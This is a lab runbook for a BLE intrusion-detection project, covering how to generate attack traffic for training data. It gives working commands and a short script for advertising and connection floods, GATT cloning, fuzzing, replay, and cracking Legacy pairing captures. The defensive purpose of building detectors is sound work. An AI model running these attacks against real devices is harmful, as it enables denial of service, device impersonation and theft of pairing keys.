# BLE Attack Simulation — Lab Runbook

Attack generators for this repo's BLE intrusion-detection pipeline. Attacks spike the
features `pcap to csv/extraction.py` computes per 1-second window
(`packets_per_second`, `unique_mac_count`, `mac_entropy`, `adv_nonconn_count`,
scan/connection activity), which the models in `models/` are trained to flag.

## Lab setup (same throughout)

- **Victim PC** = has the **Ubertooth**, acts as sniffer/capture (and optionally the target).
- **Attacker PC** = its own regular BLE adapter (`hci0`), runs the attack tools/scripts.
- **Victim device** = a Pi/PC running as a GATT peripheral, or a real BLE IoT device.

The Python scripts talk to the adapter over a **raw HCI socket** / BlueZ — no deprecated
`hcitool`, minimal installs.

## Feasibility summary for this hardware

| # | Attack | Script | Runnable here? | Note |
|---|--------|--------|----------------|------|
| 1 | **Advertising Flood (DoS)** | `flood_attack.py` | ✅ Yes | fits the extractor cleanly |
| 2 | GATT Spoofing / Cloning | — | ⚠️ Partially | needs a real victim GATT profile to clone |
| 3 | **Connection Request Flood** | `conn_flood.py` | ✅ Yes | fits the advertising-based extractor |
| 4 | GATT Fuzzing | — | ⚠️ Runnable, weak data | writes are inside a connection; extractor won't see them |
| 5 | Replay | — | ❌ No | needs a Micro:Bit injection radio (btlejack) |
| 6 | Pairing / PIN crack | — | ⚠️ Conditional | only LE **Legacy** pairing is crackable |

The two that give clean, training-ready captures with the current hardware + feature
pipeline are **Attack 1 and Attack 3**.

---

## Attack 1 — Advertising Flood (DoS)  ✅ `flood_attack.py`

Blasts non-connectable advertising PDUs, rotating a fresh random MAC every burst — that
spikes `packets_per_second`, `unique_mac_count`, `mac_entropy`, `adv_nonconn_count`.

**Victim PC (Ubertooth) — start capture FIRST:**
```bash
# -A 37 pins the primary adv channel so one Ubertooth doesn't hop and miss packets
ubertooth-btle -f -A 37 -q captures/adv_flood_run1.pcap
```

**Attacker PC:**
```bash
sudo hciconfig hci0 up
sudo python3 flood_attack.py --duration 60 --gap-ms 20 --dev 0
```

Knobs:
- `--gap-ms` is the intensity dial and maps to the existing run names: `20` ≈ the `20ms`
  captures, `100` ≈ the `100ms` captures. Drop to `5` for a heavy flood.
- Fresh random MAC per burst is deliberate — it's what drives the unique-MAC / entropy
  signature, not just raw rate.

Then run `extraction.py` on the pcap with `label = 1`.

---

## Attack 3 — Connection Request Flood  ✅ `conn_flood.py`

Hammers a connectable victim with rapid connect/disconnect attempts; each puts a
CONNECT_IND + scan traffic on air.

**Victim PC (Ubertooth) — follow connections, not just advertising:**
```bash
ubertooth-btle -f -q captures/conn_flood_run1.pcap
```

**Victim device** must be **connectable** (`bluetoothctl` → `advertise on`, or a real IoT
device sitting idle).

**Attacker PC:**
```bash
pip3 install bleak --break-system-packages
sudo hciconfig hci0 up
sudo python3 conn_flood.py --target AA:BB:CC:DD:EE:FF --duration 60 --workers 4
```

Knobs: `--workers` is the intensity dial (concurrent connect loops); `--duration` seconds.

---

## Attack 2 — GATT Spoofing / Device Cloning  ⚠️ (tool-driven, no script)

Clone a real victim's GATT profile, then impersonate it. No extra hardware; relies on
`bettercap` (recon) and `gattacker` (clone + advertise).

**Victim PC (Ubertooth):** capture running (`captures/gatt_spoof.pcap`).

**Attacker PC:**
```bash
# 1. recon the victim's services/characteristics
sudo bettercap -iface hci0
> ble.recon on
> ble.show                     # note the victim MAC + GATT layout

# 2. clone + impersonate
git clone https://github.com/securing/gattacker && cd gattacker && npm install
node ws-slave.js               # terminal 1
node scan.js -i hci0           # terminal 2: dump victim profile to JSON
node advertise.js -i hci0 -f captured_victim_profile.json
```
Shows up as a duplicate MAC / duplicate GATT device — visible in advertising captures.

---

## Attack 4 — GATT Fuzzing (malformed writes)  ⚠️ (runnable, weak for training)

Easy to run, but writes travel **inside an established connection on data channels**.
Ubertooth must follow that connection, and the current extractor only reads advertising
fields — so payloads won't populate existing features. Use only after extending the
extractor to parse ATT/L2CAP.

**Victim PC (Ubertooth):** `ubertooth-btle -f -q captures/gatt_fuzz.pcap`

**Attacker PC (random payloads via bluepy):**
```bash
pip3 install bluepy --break-system-packages
python3 - <<'PY'
from bluepy.btle import Peripheral
import random
p = Peripheral("AA:BB:CC:DD:EE:FF")
for _ in range(200):
    payload = bytes(random.randint(0,255) for _ in range(random.randint(1,20)))
    try:
        p.writeCharacteristic(0x0012, payload, withResponse=True)   # set your handle
    except Exception:
        pass
PY
```

---

## Attack 5 — Replay  ❌ (not possible with current hardware)

`btlejack` replay needs a **Micro:Bit flashed with btlejack firmware** as the injection
radio — Ubertooth can't do link-layer injection. Skip unless you add that hardware.
Reference flow:
```bash
sudo btlejack -f captures/legit_session.pcap -x     # extract a packet sequence
sudo btlejack -c AA:BB:CC:DD:EE:FF -s <sequence>    # replay against victim
```

---

## Attack 6 — Pairing / PIN crack  ⚠️ (only LE Legacy pairing)

`crackle` only breaks **LE Legacy** pairing; it fails against LE Secure Connections
(most modern devices). Ubertooth must capture the **full pairing handshake**.

**Victim PC (Ubertooth):** `ubertooth-btle -f -q captures/pairing_capture.pcap`, then
trigger a legitimate pairing.

**Attacker PC — initiate pairing:**
```bash
sudo bluetoothctl
> pair AA:BB:CC:DD:EE:FF
```

**Crack offline from the pcap (either PC):**
```bash
pip3 install crackle --break-system-packages   # or build from github.com/mikeryan/crackle
crackle -i captures/pairing_capture.pcap -o cracked_output.pcap
```

---

## Two checks before trusting any capture

- **RSSI overlap** — place the attacker roughly the same distance as a real device so
  `avg_rssi` isn't a trivial giveaway that leaks into the model.
- **Grab a benign baseline** with the attacker idle (label 0) in the same physical setup,
  so attack vs. benign windows differ by the attack, not by room/adapter artifacts.
